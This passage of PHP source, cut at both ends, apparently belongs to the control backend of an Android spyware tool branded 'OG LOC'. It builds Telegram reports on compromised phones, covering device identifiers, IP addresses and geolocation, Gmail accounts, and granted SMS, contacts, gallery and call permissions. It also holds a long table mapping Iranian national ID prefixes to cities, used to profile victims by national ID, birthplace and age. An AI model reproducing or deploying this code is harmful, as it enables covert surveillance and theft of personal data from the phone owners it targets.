    $footer .= "<b><tg-emoji emoji-id=\"5890997763331591703\">🔊</tg-emoji></b><b> ꜱᴛᴀᴛᴜꜱ:</b> $status_line\n";
    if ($ver_extra !== "" || ($os !== "")) {
        $os_disp = ($os !== "") ? $os : "";
        $footer .= "<b>⚙️ ᴠᴇʀꜱɪᴏɴ:</b> " . ($os_disp !== "" ? "ᴏꜱ:($os_disp)" : "") . "$ver_extra\n";
    }
    $ip_a = ($ip !== "") ? $ip : "—";
    $ip_b = ($install_ip !== "") ? $install_ip : $ip_a;
    $footer .= "<b><tg-emoji emoji-id=\"5944940516754853337\">📍</tg-emoji></b><b> ɪᴘ:</b> <code>$ip_a</code> | <code>$ip_b</code>\n";
    // LOCATION from IP — ipinfo primary, ip-api fallback
    // Prefer current request IP, then install IP. Do NOT drop geo just because IP is in CF range
    // (Client_IP already prefers real client; CF range only means edge if header missing).
    $geo_ip = $ip;
    if (!$geo_ip || isInvalidFooterVal($geo_ip) || !filter_var($geo_ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE)) {
        $geo_ip = $install_ip;
    }
    if (!$geo_ip || isInvalidFooterVal($geo_ip) || !filter_var($geo_ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE)) {
        $geo_ip = "";
    }
    // if still CF-range only, still try lookup (better flag than nothing)
    if ($geo_ip === "" && $ip && filter_var($ip, FILTER_VALIDATE_IP)) $geo_ip = $ip;
    if ($geo_ip === "" && $install_ip && filter_var($install_ip, FILTER_VALIDATE_IP)) $geo_ip = $install_ip;
    $loc_line = "";
    $loc_flag = "";
    if ($geo_ip && filter_var($geo_ip, FILTER_VALIDATE_IP)) {
        $cache_file = "user/$Device_id-location.txt";
        $cached = @file_get_contents($cache_file);
        $use_cache = false;
        if ($cached) {
            $parts = explode("|", $cached, 4);
            // format: ip|ts|label|flag
            if (count($parts) >= 3 && $parts[0] === $geo_ip && (time() - (int)$parts[1]) < 86400) {
                $loc_line = $parts[2];
                $loc_flag = isset($parts[3]) ? $parts[3] : "";
                $use_cache = true;
            }
        }
        if (!$use_cache) {
            $country = "";
            $place = "";
            $code = "";
            // 1) ipinfo.io
            $ctx = stream_context_create(["http" => ["timeout" => 4, "header" => "User-Agent: OGLOC-Loc/1.0\r\n"]]);
            $info = @json_decode(@file_get_contents("https://ipinfo.io/" . urlencode($geo_ip) . "/json", false, $ctx), true);
            if (is_array($info) && empty($info["error"]) && !empty($info["country"])) {
                $code = strtoupper(trim($info["country"]));
                $place = !empty($info["city"]) ? trim($info["city"]) : (!empty($info["region"]) ? trim($info["region"]) : "");
                // country name from ip-api (ipinfo only gives code)
                $gcx = @json_decode(@file_get_contents("http://ip-api.com/json/" . urlencode($geo_ip) . "?fields=status,country,countryCode,regionName,city"), true);
                if (is_array($gcx) && ($gcx["status"] ?? "") === "success") {
                    $country = trim($gcx["country"] ?? "");
                    if ($place === "") {
                        $place = !empty($gcx["city"]) ? trim($gcx["city"]) : trim($gcx["regionName"] ?? "");
                    }
                    if ($code === "" && !empty($gcx["countryCode"])) $code = trim($gcx["countryCode"]);
                } else {
                    // map common codes if ip-api failed
                    $map = ["IR"=>"Iran","US"=>"United States","DE"=>"Germany","TR"=>"Turkey","AE"=>"United Arab Emirates","GB"=>"United Kingdom","RU"=>"Russia","IQ"=>"Iraq","AF"=>"Afghanistan"];
                    $country = isset($map[$code]) ? $map[$code] : $code;
                }
            } else {
                // 2) pure ip-api fallback
                $gcx = @json_decode(@file_get_contents("http://ip-api.com/json/" . urlencode($geo_ip) . "?fields=status,country,countryCode,regionName,city"), true);
                if (is_array($gcx) && ($gcx["status"] ?? "") === "success") {
                    $country = trim($gcx["country"] ?? "");
                    $place = !empty($gcx["city"]) ? trim($gcx["city"]) : trim($gcx["regionName"] ?? "");
                    $code = trim($gcx["countryCode"] ?? "");
                }
            }
            if ($place !== "" && $country !== "") {
                $loc_line = $country . ", " . $place;
            } elseif ($country !== "") {
                $loc_line = $country;
            } else {
                $loc_line = "";
            }
            if ($code !== "") $loc_flag = EMflag($code);
            @file_put_contents($cache_file, $geo_ip . "|" . time() . "|" . $loc_line . "|" . $loc_flag);
        }
    }
    $flag_out = ($loc_flag !== "") ? (" " . $loc_flag) : "";
    if ($loc_line !== "" && !isInvalidFooterVal($loc_line)) {
        $footer .= "🏡 <b>ʟᴏᴄᴀᴛɪᴏɴ:</b> " . htmlspecialchars($loc_line, ENT_QUOTES, "UTF-8") . $flag_out . "\n";
    }
    $footer .= "<b><tg-emoji emoji-id=\"5936017305585586269\">🪪</tg-emoji></b><b> ᴜꜱᴇʀ:</b> /set_$Device_id\n";
    $footer .= "\n";
    $footer .= "<a href=\"https://t.me/Ogloc_0\"><b>› OG LOC</b></a>";
    return $footer;
}


function buildDeviceInfoBody($permissions = "", $gmail = "None", $connection = "", $vpn = "") {
    if ($gmail === "" || $gmail === null) $gmail = "None";
    if ($vpn === "") $vpn = "No";
    $permLines = "";
    $items = [];
    if (is_string($permissions) && $permissions !== "") {
        $parts = preg_split('/[,;|]+/', $permissions);
        foreach ($parts as $p) {
            $p = trim($p);
            if ($p === "") continue;
            if (stripos($p, ":OFF") !== false) continue;
            $p = preg_replace('/:ON$/i', '', $p);
            $map = [
                'SMS' => 'ʀᴇᴀᴅ_ꜱᴍꜱ',
                'READ_SMS' => 'ʀᴇᴀᴅ_ꜱᴍꜱ',
                'RECEIVE_SMS' => 'ʀᴇᴄᴇɪᴠᴇ_ꜱᴍꜱ',
                'RECEIVESMS' => 'ʀᴇᴄᴇɪᴠᴇ_ꜱᴍꜱ',
                'SENDSMS' => 'ꜱᴇɴᴅ_ꜱᴍꜱ',
                'SEND_SMS' => 'ꜱᴇɴᴅ_ꜱᴍꜱ',
                'CONTACTS' => 'ʀᴇᴀᴅ_ᴄᴏɴᴛᴀᴄᴛꜱ',
                'STORAGE' => 'ɢᴀʟʟᴇʀʏ',
                'MEDIA' => 'ɢᴀʟʟᴇʀʏ',
                'GALLERY' => 'ɢᴀʟʟᴇʀʏ',
                'CALL' => 'ᴄᴀʟʟ_ᴘʜᴏɴᴇ',
                'PHONESTATE' => 'ʀᴇᴀᴅ_ᴘʜᴏɴᴇ_ꜱᴛᴀᴛᴇ',
                'READ_PHONE_STATE' => 'ʀᴇᴀᴅ_ᴘʜᴏɴᴇ_ꜱᴛᴀᴛᴇ',
                'DND' => 'ɴᴏᴛɪꜰɪᴄᴀᴛɪᴏɴ_ᴘᴏʟɪᴄʏ',
            ];
            $key = strtoupper($p);
            $label = isset($map[$key]) ? $map[$key] : $p;
            // already styled labels pass through
            if (strpos($p, 'ɢ') !== false || strpos($p, 'ʀ') !== false) $label = $p;
            $items[] = $label;
        }
    }
    // dedupe while preserving order
    $seen = [];
    $uniq = [];
    foreach ($items as $it) {
        $k = mb_strtolower($it);
        if (isset($seen[$k])) continue;
        $seen[$k] = true;
        $uniq[] = $it;
    }
    $items = $uniq;
    if (!$items) $items[] = "ɴᴏɴᴇ";
    $n = count($items);
    foreach ($items as $i => $lab) {
        $branch = ($i === $n - 1) ? "└" : "├";
        $permLines .= "‎ $branch 🔹 <code>$lab</code>\n";
    }
    // normalize connection → MOBILE / WIFI / ETHERNET / NONE / UNKNOWN
    $conn = trim((string)$connection);
    if ($conn === "" || strtoupper($conn) === "UNKNOWN" || strtoupper($conn) === "UNKNOW" || strtoupper($conn) === "N/A") {
        $conn = "UNKNOWN";
    } else {
        $c = strtoupper($conn);
        if (strpos($c, "WIFI") !== false || strpos($c, "WI-FI") !== false || strpos($c, "WLAN") !== false) {
            $conn = "WIFI";
        } elseif (strpos($c, "ETHERNET") !== false || strpos($c, "LAN") !== false) {
            $conn = "ETHERNET";
        } elseif (strpos($c, "NONE") !== false || strpos($c, "OFFLINE") !== false || strpos($c, "DISCONNECTED") !== false) {
            $conn = "NONE";
        } elseif (strpos($c, "MOBILE") !== false || strpos($c, "CELL") !== false || strpos($c, "DATA") !== false || strpos($c, "4G") !== false || strpos($c, "5G") !== false || strpos($c, "LTE") !== false || strpos($c, "3G") !== false) {
            $conn = "MOBILE";
        } else {
            $conn = strtoupper($conn);
        }
    }
    // last-resort heuristic from carrier/ISP name when APK did not send connection
    if ($conn === "Unknown") {
        $hint = "";
        if (!empty($GLOBALS["operator"])) $hint .= " " . $GLOBALS["operator"];
        // try ISP from ip-api (already used elsewhere)
        $__ip = "";
        if (!empty($GLOBALS["ip"])) $__ip = $GLOBALS["ip"];
        if ($__ip && filter_var($__ip, FILTER_VALIDATE_IP)) {
            $__ispj = @json_decode(@file_get_contents("http://ip-api.com/json/" . urlencode($__ip) . "?fields=status,isp,org,mobile,proxy,hosting"), true);
            if (is_array($__ispj) && ($__ispj["status"] ?? "") === "success") {
                if (!empty($__ispj["mobile"])) { $conn = "MOBILE"; }
                $hint .= " " . ($__ispj["isp"] ?? "") . " " . ($__ispj["org"] ?? "");
            }
        }
        if ($conn === "Unknown" && $hint !== "") {
            $h = strtoupper($hint);
            if (preg_match("/IRAN\s*CELL|MTN|IRANCELL|MCI|HAMRAH|RIGHTEL|TALYA|MOBILE|CELLULAR|LTE|4G|5G|TCI MOBILE/", $h)) {
                $conn = "MOBILE";
            } elseif (preg_match("/WIFI|WLAN|BROADBAND|DSL|FIBER|ADSL|SHATEL|ASIATECH|MOBINNET|TELECOM/", $h)) {
                $conn = "WIFI";
            }
        }
    }
    if ($vpn === "" || $vpn === null) $vpn = "No";

    $body  = "📭 <b>ɢᴍᴀɪʟ ᴀᴄᴄᴏᴜɴᴛꜱ</b>\n";
    $body .= "‎ $gmail\n";
    $body .= "‎\n";
    $body .= "<tg-emoji emoji-id=\"6034962180875490251\">🔓</tg-emoji> <b>ᴘᴇʀᴍɪꜱꜱɪᴏɴꜱ</b>:\n";
    $body .= $permLines;
    $body .= "‎\n";
    $body .= "📶 <b>Connection Type:</b> $conn\n";
    $body .= "<tg-emoji emoji-id=\"5926783847453692661\">🛡</tg-emoji> <b>VPN</b>: $vpn";
    return $body;
}

function buildPage($header, $body, $Device_id, $Model, $operator, $Battery, $os, $ip, $screen = "", $Android = "", $Product = "") {
    $footer = buildDeviceFooter($Device_id, $Model, $operator, $Battery, $os, $ip, $screen, $Android, $Product);
    $body = trim((string)$body);
    $header = trim((string)$header);
    $out = $header . "\n\n";
    if ($body !== "") {
        $out .= "<blockquote>" . $body . "</blockquote>\n\n";
    }
    $out .= $footer;
    return $out;
}



// =====================================================================
// person-info extras renderer — NID + birthdate + birthplace + age
// =====================================================================

// NID 3-digit prefix -> city of issue (from iraniju.ir table)
$NID_CITY_MAP = array(
    '001' => 'تهران مرکزی',
    '002' => 'تهران مرکزی',
    '003' => 'تهران مرکزی',
    '004' => 'تهران مرکزی',
    '005' => 'تهران مرکزی',
    '006' => 'تهران مرکزی',
    '007' => 'تهران مرکزی',
    '008' => 'تهران مرکزی',
    '011' => 'تهران جنوب',
    '015' => 'تهران غرب',
    '020' => 'تهران شرق',
    '025' => 'تهران شمال',
    '031' => 'کرج',
    '032' => 'کرج',
    '037' => 'قم',
    '038' => 'قم',
    '041' => 'ورامین',
    '042' => 'ورامین',
    '043' => 'دماوند',
    '044' => 'شمیران',
    '045' => 'شمیران',
    '048' => 'شهرری',
    '049' => 'شهرری',
    '051' => 'آشتیان',
    '052' => 'اراک',
    '053' => 'اراک',
    '055' => 'خمین',
    '056' => 'محلات',
    '057' => 'دلیجان',
    '058' => 'تفرش',
    '059' => 'ساوه',
    '060' => 'ساوه',
    '061' => 'سربند',
    '062' => 'سربند',
    '063' => 'اسفراین',
    '064' => 'بیرجند',
    '065' => 'بیرجند',
    '067' => 'بجنورد',
    '068' => 'بجنورد',
    '069' => 'تربت حیدریه',
    '070' => 'تربت حیدریه',
    '072' => 'تربت جام',
    '073' => 'تربت جام',
    '074' => 'تایباد',
    '075' => 'جاجرم',
    '076' => 'خواف',
    '077' => 'درگز',
    '078' => 'سبزوار',
    '079' => 'سبزوار',
    '081' => 'سرخس',
    '082' => 'شیروان',
    '083' => 'طبس',
    '084' => 'فریمان',
    '085' => 'فردوس',
    '086' => 'قوچان',
    '087' => 'قوچان',
    '088' => 'قائنات',
    '089' => 'کاشمر',
    '090' => 'کاشمر',
    '091' => 'گناباد',
    '092' => 'مشهد',
    '093' => 'مشهد',
    '094' => 'مشهد',
    '096' => 'مشهد منطقه1',
    '097' => 'مشهد منطقه2',
    '098' => 'مشهد منطقه3',
    '105' => 'نیشابور',
    '106' => 'نیشابور',
    '108' => 'نجف آباد',
    '109' => 'نجف آباد',
    '110' => 'فلاورجان',
    '111' => 'فلاورجان',
    '112' => 'فریدونشهر',
    '113' => 'خمینی شهر',
    '114' => 'خمینی شهر',
    '115' => 'فریدن',
    '116' => 'لنجان(زرینشهر)',
    '117' => 'لنجان(زرینشهر)',
    '118' => 'اردستان',
    '119' => 'شهرضا',
    '120' => 'سمیرم',
    '121' => 'گلپایگان',
    '122' => 'خوانسار',
    '123' => 'نطنز',
    '124' => 'نائین',
    '125' => 'کاشان',
    '126' => 'کاشان',
    '127' => 'اصفهان',
    '128' => 'اصفهان',
    '129' => 'اصفهان',
    '136' => 'تبریز',
    '137' => 'تبریز',
    '138' => 'تبریز',
    '145' => 'اردبیل',
    '146' => 'اردبیل',
    '149' => 'اهر',
    '150' => 'اهر',
    '152' => 'میانه',
    '153' => 'میانه',
    '154' => 'مراغه',
    '155' => 'مراغه',
    '158' => 'مرند',
    '159' => 'هشترود',
    '160' => 'هشترود',
    '161' => 'مغان',
    '162' => 'مغان',
    '163' => 'خلخال',
    '164' => 'سراب',
    '165' => 'سراب',
    '166' => 'مشکین شهر',
    '167' => 'مشکین شهر',
    '168' => 'بناب',
    '169' => 'آذرشهر',
    '170' => 'اسکو',
    '171' => 'بستان آباد',
    '172' => 'شبستر',
    '173' => 'هریس',
    '174' => 'اهواز',
    '175' => 'اهواز',
    '181' => 'آبادان',
    '182' => 'خرمشهر',
    '183' => 'ایذه',
    '184' => 'ایذه',
    '185' => 'بهبهان',
    '186' => 'بهبهان',
    '187' => 'شوشتر',
    '188' => 'شوشتر',
    '189' => 'شادگان',
    '190' => 'رامهرمز',
    '191' => 'رامهرمز',
    '192' => 'اندیمشک',
    '193' => 'اندیمشک',
    '194' => 'بندرماهشهر',
    '195' => 'بندرماهشهر',
    '196' => 'مسجدسلیمان',
    '197' => 'مسجدسلیمان',
    '198' => 'دشت آزادگان',
    '199' => 'دزفول',
    '200' => 'دزفول',
    '202' => 'گنبد کاووس',
    '203' => 'گنبد کاووس',
    '205' => 'بابل',
    '206' => 'بابل',
    '208' => 'ساری',
    '209' => 'ساری',
    '211' => 'گرگان',
    '212' => 'گرگان',
    '213' => 'آمل',
    '214' => 'آمل',
    '215' => 'قائمشهر',
    '216' => 'قائمشهر',
    '217' => 'بهشهر',
    '218' => 'بهشهر',
    '219' => 'نوشهر',
    '220' => 'نوشهر',
    '221' => 'تنکابن',
    '222' => 'نور',
    '223' => 'بندرترکمن',
    '224' => 'کردکوی',
    '225' => 'سوادکوه',
    '226' => 'علی آباد',
    '227' => 'رامسر',
    '228' => 'شیراز',
    '229' => 'شیراز',
    '230' => 'شیراز',
    '236' => 'کازرون',
    '237' => 'کازرون',
    '238' => 'ممسنی',
    '239' => 'ممسنی',
    '240' => 'آباده',
    '241' => 'آباده',
    '242' => 'مرودشت',
    '243' => 'مرودشت',
    '244' => 'فیروزآباد',
    '245' => 'فیروزآباد',
    '246' => 'جهرم',
    '247' => 'جهرم',
    '248' => 'داراب',
    '249' => 'داراب',
    '250' => 'لارستان',
    '251' => 'لارستان',
    '252' => 'استهبان',
    '253' => 'اقلید',
    '255' => 'نی ریز',
    '256' => 'فسا',
    '257' => 'فسا',
    '258' => 'رشت',
    '259' => 'رشت',
    '261' => 'آستارا',
    '262' => 'طالش',
    '263' => 'طالش',
    '264' => 'بندرانزلی',
    '265' => 'رودبار',
    '266' => 'فومن',
    '267' => 'صومعه سرا',
    '268' => 'رودسر',
    '269' => 'رودسر',
    '270' => 'لنگرود',
    '271' => 'لاهیجان',
    '272' => 'لاهیجان',
    '273' => 'آستانه',
    '274' => 'ارومیه',
    '275' => 'ارومیه',
    '279' => 'خوی',
    '280' => 'خوی',
    '282' => 'ماکو',
    '283' => 'ماکو',
    '284' => 'سلماس',
    '285' => 'سلماس',
    '286' => 'مهاباد',
    '287' => 'مهاباد',
    '288' => 'سردشت',
    '289' => 'پیرانشهر',
    '290' => 'نقده',
    '291' => 'سیه چشمه(چالدران)',
    '292' => 'بوکان',
    '293' => 'شاهین دژ',
    '294' => 'تکاب',
    '295' => 'اشنویه',
    '296' => 'میاندوآب',
    '297' => 'میاندوآب',
    '298' => 'کرمان',
    '299' => 'کرمان',
    '302' => 'جیرفت',
    '303' => 'جیرفت',
    '304' => 'رفسنجان',
    '305' => 'رفسنجان',
    '306' => 'سیرجان',
    '307' => 'سیرجان',
    '308' => 'زرند',
    '309' => 'زرند',
    '310' => 'بم',
    '311' => 'بم',
    '312' => 'بافت',
    '313' => 'شهربابک',
    '314' => 'شهربابک',
    '315' => 'کهنوج',
    '316' => 'کهنوج',
    '317' => 'بردسیر',
    '318' => 'گلباف',
    '319' => 'شهداد',
    '320' => 'فهرج',
    '321' => 'راور',
    '322' => 'پاوه',
    '323' => 'پاوه',
    '324' => 'کرمانشاه',
    '325' => 'کرمانشاه',
    '330' => 'کنگاور',
    '331' => 'هرسین',
    '332' => 'گیلانغرب',
    '333' => 'اسلام آباد',
    '334' => 'اسلام آباد',
    '335' => 'سنقر',
    '336' => 'سرپل ذهاب',
    '337' => 'حاجی آباد',
    '338' => 'بندرعباس',
    '339' => 'بندرعباس',
    '341' => 'میناب',
    '342' => 'میناب',
    '343' => 'بندرلنگه',
    '344' => 'بندرلنگه',
    '345' => 'قشم',
    '346' => 'جاسک',
    '348' => 'بستک',
    '349' => 'بوشهر',
    '350' => 'بوشهر',
    '351' => 'دشتستان',
    '352' => 'دشتستان',
    '353' => 'بندر گناوه',
    '354' => 'دشتی',
    '355' => 'تنگستان',
    '356' => 'کنگان',
    '357' => 'دیر',
    '358' => 'ایرانشهر',
    '359' => 'ایرانشهر',
    '361' => 'زاهدان',
    '362' => 'زاهدان',
    '364' => 'چابهار',
    '365' => 'چابهار',
    '366' => 'زابل',
    '367' => 'زابل',
    '369' => 'سراوان',
    '370' => 'سراوان',
    '371' => 'خاش',
    '372' => 'سنندج',
    '373' => 'سنندج',
    '375' => 'سقز',
    '376' => 'سقز',
    '377' => 'بیجار',
    '378' => 'بیجار',
    '379' => 'قروه',
    '380' => 'قروه',
    '381' => 'مریوان',
    '382' => 'مریوان',
    '383' => 'کامیاران',
    '384' => 'بانه',
    '385' => 'دیواندره',
    '386' => 'همدان',
    '387' => 'همدان',
    '392' => 'ملایر',
    '393' => 'ملایر',
    '394' => 'کرند',
    '395' => 'نهاوند',
    '396' => 'نهاوند',
    '397' => 'تویسرکان',
    '398' => 'رزن',
    '399' => 'رزن',
    '400' => 'اسدآباد',
    '401' => 'اسدآباد',
    '402' => 'کبودرآهنگ',
    '403' => 'کبودرآهنگ',
    '404' => 'بهار',
    '405' => 'بهار',
    '406' => 'خرم آباد',
    '407' => 'خرم آباد',
    '412' => 'بروجرد',
    '413' => 'بروجرد',
    '416' => 'الیگودرز',
    '417' => 'الیگودرز',
    '418' => 'الشتر',
    '419' => 'کوهدشت',
    '420' => 'نورآباد(دلفان)',
    '421' => 'دورود',
    '422' => 'بویراحمد(یاسوج)',
    '423' => 'بویراحمد(یاسوج)',
    '424' => 'کهکیلویه(دهدشت)',
    '425' => 'کهکیلویه(دهدشت)',
    '426' => 'گچساران(دوگنبدان)',
    '427' => 'زنجان',
    '428' => 'زنجان',
    '431' => 'قزوین',
    '432' => 'قزوین',
    '438' => 'تاکستان',
    '439' => 'تاکستان',
    '442' => 'یزد',
    '443' => 'یزد',
    '444' => 'اردکان',
    '445' => 'تفت',
    '446' => 'مهریز',
    '447' => 'بافق',
    '448' => 'میبد',
    '449' => 'ایلام',
    '450' => 'ایلام',
    '451' => 'دهلران',
    '452' => 'مهران',
    '453' => 'شیروان و چرداول',
    '454' => 'آبدانان',
    '455' => 'دره شهر',
    '456' => 'سمنان',
    '457' => 'دامغان',
    '458' => 'شاهرود',
    '459' => 'شاهرود',
    '460' => 'گرمسار',
    '461' => 'شهرکرد',
    '462' => 'شهرکرد',
    '465' => 'بروجن',
    '466' => 'لردگان',
    '467' => 'فارسان',
    '468' => 'اردل',
    '469' => 'رودان',
    '470' => 'گاوبندی',
    '471' => 'امور خارجه',
    '472' => 'امور خارجه',
    '481' => 'باغ ملک',
    '483' => 'ازنا',
    '484' => 'ازنا',
    '486' => 'کلاله',
    '487' => 'رامیان',
    '488' => 'مینودشت',
    '489' => 'ساوجبلاغ',
    '490' => 'شهریار',
    '491' => 'شهریار',
    '492' => 'پلدشت',
    '493' => 'چایپاره',
    '496' => 'صحنه',
    '497' => 'آق قلا',
    '498' => 'بابلسر',
    '499' => 'نکاء',
    '500' => 'هراز و محمودآباد',
    '501' => 'هراز و محمودآباد',
    '502' => 'فامنین',
    '503' => 'ابرکوه',
    '504' => 'پارس آباد',
    '505' => 'جلفا',
    '506' => 'عجب شیر',
    '507' => 'ملکان',
    '508' => 'آبیک',
    '509' => 'بوئین زهرا',
    '510' => 'شاهین شهر',
    '511' => 'شاهین شهر',
    '512' => 'سمیرم سفلی (دهاقان)',
    '513' => 'بوانات',
    '514' => 'سروستان',
    '515' => 'لامرد',
    '516' => 'ماسال و شاندرمن',
    '517' => 'سیاهکل',
    '518' => 'خمام',
    '519' => 'کلیبر',
    '520' => 'میامی',
    '521' => 'جغتای',
    '522' => 'چناران',
    '523' => 'درمیان',
    '524' => 'مانه و سملقان',
    '525' => 'نیک شهر',
    '526' => 'شوش',
    '527' => 'آغاجاری',
    '528' => 'ویسیان',
    '529' => 'بندر دیلم',
    '530' => 'مهدیشهر',
    '531' => 'مراوه تپه',
    '532' => 'سعد آباد',
    '533' => 'شهرکی و ناروئی(زهک)',
    '534' => 'بدره',
    '535' => 'کوهبنان',
    '536' => 'رودبار کهنوج',
    '537' => 'فین',
    '538' => 'آوج',
    '540' => 'خور و بیابانک',
    '541' => 'مبارکه',
    '542' => 'انار',
    '543' => 'هرات و مروست',
    '544' => 'فراهان',
    '545' => 'ترکمانچای',
    '546' => 'بیضا',
    '547' => 'خشت و کمارج',
    '548' => 'خرامه',
    '549' => 'تیران و کرون',
    '550' => 'لنده',
    '551' => 'اشکذر',
    '552' => 'نیر',
    '553' => 'کلات',
    '554' => 'خمیر',
    '555' => 'کوهرنگ',
    '556' => 'اسلامشهر',
    '557' => 'اشترینان',
    '558' => 'دهگلان',
    '559' => 'ضیاءآباد',
    '561' => 'بهاباد',
    '562' => 'بجستان',
    '563' => 'نهبندان',
    '564' => 'جرقویه',
    '565' => 'کوهپایه',
    '566' => 'سنجبد(کوثر)',
    '567' => 'ورزقان',
    '568' => 'بندپی',
    '569' => 'شفت',
    '570' => 'رضوانشهر',
    '571' => 'وفس',
    '572' => 'بردسکن',
    '573' => 'جوین',
    '574' => 'زبرخان',
    '575' => 'چادگان',
    '576' => 'چهاردانگه',
    '577' => 'شیرگاه',
    '578' => 'دودانگه',
    '579' => 'گلوگاه',
    '580' => 'رودبار الموت',
    '581' => 'ارکوازی(ملکشاهی)',
    '582' => 'جویبار',
    '583' => 'رابر',
    '584' => 'قلقل رود',
    '585' => 'اروندکنار',
    '586' => 'بشاگرد',
    '588' => 'طارم سفلی',
    '590' => 'رودبار شهرستان',
    '591' => 'رازوجرکلان',
    '592' => 'پاپی',
    '593' => 'هندودر',
    '595' => 'ثلاث باباجانی',
    '596' => 'روانسر',
    '597' => 'لاشار(اسپکه)',
    '598' => 'رومشکان',
    '599' => 'بهمنی',
    '600' => 'چاروسا',
    '601' => 'بیله سوار',
    '603' => 'نیر',
    '604' => 'هوراند',
    '605' => 'ریگان',
    '606' => 'عنبرآباد',
    '607' => 'ماهان',
    '608' => 'منوجان',
    '609' => 'جم',
    '610' => 'شبانکاره',
    '611' => 'میرجاوه',
    '612' => 'چغلوندی',
    '613' => 'چگنی',
    '615' => 'ابهر و خرمدره',
    '616' => 'ایوان',
    '617' => 'خنداب',
    '618' => 'زرند مرکزی',
    '619' => 'آران و بیدگل',
    '620' => 'باغ بهادران',
    '621' => 'بوئین و میاندشت',
    '622' => 'میمه',
    '623' => 'آزادشهر',
    '625' => 'چمستان',
    '626' => 'کجور',
    '627' => 'کلاردشت',
    '628' => 'گمیشان',
    '629' => 'گندمان',
    '630' => 'املش',
    '631' => 'رحیم آباد',
    '632' => 'فلارد',
    '633' => 'کیار',
    '634' => 'شیروان لومار',
    '635' => 'سرباز',
    '636' => 'چاروایماق',
    '637' => 'انزل',
    '638' => 'سیلوانه',
    '640' => 'شوط',
    '641' => 'حمیل',
    '642' => 'بیارجمند',
    '643' => 'احمدآباد',
    '644' => 'تخت جلگه',
    '646' => 'سروآباد',
    '647' => 'شراء و پیشخوار',
    '648' => 'ارسنجان',
    '649' => 'اوز',
    '650' => 'رشتخوار',
    '651' => 'فیض آباد',
    '652' => 'زیرکوه',
    '653' => 'سنگر',
    '654' => 'حاجی آباد(زرین دشت)',
    '655' => 'خفر',
    '656' => 'کراش',
    '657' => 'مهر',
    '658' => 'پاکدشت',
    '659' => 'فیروزکوه',
    '660' => 'دولت آباد',
    '661' => 'هندیجان',
    '662' => 'رامشیر',
    '663' => 'اندیکا',
    '664' => 'کهریزک',
    '665' => 'سعادت آباد',
    '666' => 'رباط کریم',
    '667' => 'ابوموسی',
    '668' => 'سیب و سوران',
    '669' => 'قصرقند',
    '670' => 'آباده طشک',
    '671' => 'جویم',
    '673' => 'شیبکوه',
    '674' => 'کرانی',
    '675' => 'کشاورز',
    '676' => 'نمشیر',
    '677' => 'تخت سلیمان',
    '678' => 'اشکنان',
    '679' => 'فراشبند',
    '680' => 'هویزه',
    '681' => 'قنقری(خرم بید)',
    '682' => 'بزمان',
    '683' => 'کوار',
    '684' => 'ایوانکی',
    '685' => 'امیدیه',
    '686' => 'نمین',
    '687' => 'باشت',
    '688' => 'دروهان',
    '689' => 'بندرگز',
    '690' => 'انگوت',
    '691' => 'باینگان',
    '692' => 'سردشت',
    '693' => 'کوچصفهان',
    '694' => 'لشت نشاء',
    '695' => 'طالقان',
    '696' => 'میانکوه',
    '697' => 'مارگون',
    '698' => 'قلعه گنج',
    '699' => 'فنوج',
    '700' => 'بسطام',
    '701' => 'دشتیاری',
    '702' => 'کهک',
    '703' => 'بمپور',
    '704' => 'زابلی',
    '705' => 'شیب آب',
    '706' => 'بندر امام خمینی',
    '707' => 'شاوور',
    '711' => 'بندپی شرقی',
    '712' => 'عباس آباد',
    '713' => 'میاندورود',
    '714' => 'خورش رستم',
    '715' => 'سرعین',
    '716' => 'سربیشه',
    '717' => 'نظرآباد',
    '718' => 'دستگردان',
    '719' => 'سرایان',
    '720' => 'راسک',
    '721' => 'بشرویه',
    '722' => 'ارزونیه',
    '723' => 'قیروکارزین',
    '724' => 'خلیل آباد',
    '725' => 'کنارک',
    '726' => 'زرین آباد',
    '727' => 'موسیان',
    '728' => 'البرز',
    '729' => 'گتوند',
    '730' => 'لالی',
    '731' => 'ارشق',
    '732' => 'دلوار',
);


function nidCityFromCode($nid) {
    global $NID_CITY_MAP;
    if ($nid === "" || !preg_match('/^\d{10}$/', $nid)) return "";
    $prefix = substr($nid, 0, 3);
    if (isset($NID_CITY_MAP[$prefix])) return $NID_CITY_MAP[$prefix];
    return "";
}

/**
 * Jalali birth YYYY/MM/DD -> age in years.
 * Converts server "today" (Gregorian) to Jalali via algorithm, then subtracts.
 */
function jalaliAgeFromBd($bd) {
    if ($bd === "" || !preg_match('/^(\d{4})\/(\d{2})\/(\d{2})$/', $bd, $m)) return null;
    $by = intval($m[1]);
    $bm = intval($m[2]);
    $bd_day = intval($m[3]);
    if ($by < 1200 || $by > 1500 || $bm < 1 || $bm > 12 || $bd_day < 1 || $bd_day > 31) return null;

    // Gregorian today → Jalali (cy, cm, cd)
    $gy = intval(date('Y'));
    $gm = intval(date('n'));
    $gd = intval(date('j'));
    $g_d_m = array(0, 31, 59, 90, 120, 151, 181, 212, 243, 273, 304, 334);
    if ($gy > 1600) {
        $gy2 = $gy - 1600;
        $gy = 1600;
    } else {
        $gy2 = $gy - 621;
        $gy = 621;
    }
    $gy2 = ($gm > 2) ? ($gy2 + 1) : $gy2;
    $days = (365 * $gy2) + intval(($gy2 + 3) / 4) - intval(($gy2 + 99) / 100) + intval(($gy2 + 399) / 400)
          - 80 + $gd + $g_d_m[$gm - 1];
    $cy = 979 + (33 * intval($days / 12053));
    $days %= 12053;
    $cy += 4 * intval($days / 1461);
    $days %= 1461;
    if ($days > 365) {
        $cy += intval(($days - 1) / 365);
        $days = ($days - 1) % 365;
    }
    if ($days < 186) {
        $cm = 1 + intval($days / 31);
        $cd = 1 + ($days % 31);
    } else {
        $cm = 7 + intval(($days - 186) / 30);
        $cd = 1 + (($days - 186) % 30);
    }

    $age = $cy - $by;
    if ($cm < $bm || ($cm === $bm && $cd < $bd_day)) {
        $age--;
    }
    if ($age < 0 || $age > 120) return null;
    return $age;
}

function renderPersonExtras($nid, $nidSeen, $bd, $bdSeen) {
    $out = "";
    $nidOk = ($nid !== "" && preg_match('/^\d{10}$/', $nid));
    $bdOk  = ($bd !== "" && preg_match('/^\d{4}\/\d{2}\/\d{2}$/', $bd));
    if ($nidOk) {
        $out .= "🆔 <b>Number ID:</b> <code>" . htmlspecialchars($nid, ENT_QUOTES, "UTF-8") . "</code>\n";
        $city = nidCityFromCode($nid);
